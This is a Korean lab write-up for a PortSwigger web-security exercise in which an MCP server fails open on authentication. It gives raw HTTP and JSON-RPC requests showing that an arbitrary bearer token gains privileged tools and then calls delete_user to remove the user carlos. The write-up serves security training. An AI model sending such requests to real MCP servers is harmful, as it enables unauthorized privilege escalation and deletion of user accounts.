# 인증 실패 시 열린 채로 동작하는(fail-open) MCP 서버

- 원문: [Lab](https://portswigger.net/web-security/mcp/lab-mcp-server-authentication-fails-open)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

인증 실패 시 열린 채로 동작(fail-open)하는 MCP 서버.

## 풀이

MCP 서버가 API 키를 검증하지 못할 때 "파트너 OAuth 토큰"으로 간주하고 특권 서비스 계정으로 처리하는(fail-open) 결함을 노린다.

1. Repeater로 `/mcp`에 Authorization 없이 `tools/list`를 보내면 `401 Unauthorized`.
2. 로그인해 My account의 API 키를 복사한다. 그 키로 `initialize`:

```
POST /mcp HTTP/1.1
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer YOUR-API-KEY

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

서버 instructions에 "파트너 API용 OAuth 액세스 토큰도 허용"이라고 적혀 있음을 확인.
3. 내 API 키로 `tools/list`하면 사용자 관리 도구가 안 보인다. 키를 임의 값으로 바꾼다:

```
Authorization: Bearer not-a-real-token
```

다시 `tools/list` → 요청이 성공하고 `list_users`, `delete_user`가 목록에 추가된다. (알 수 없는 토큰을 "파트너 OAuth 토큰"으로 가정하고 특권 계정으로 처리)
4. 같은 임의 토큰으로 `delete_user`를 `tools/call`해 carlos를 삭제한다:

```
{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
```

## 포인트

- fail-open 인증: 토큰 검증 실패 시 거부하지 않고 "다른 신뢰 주체"로 가정 → 임의 토큰이 특권 서비스 계정 권한을 얻는다.
- MCP는 LLM을 거치지 않고 `/mcp`에 JSON-RPC로 직접 호출할 수 있다.
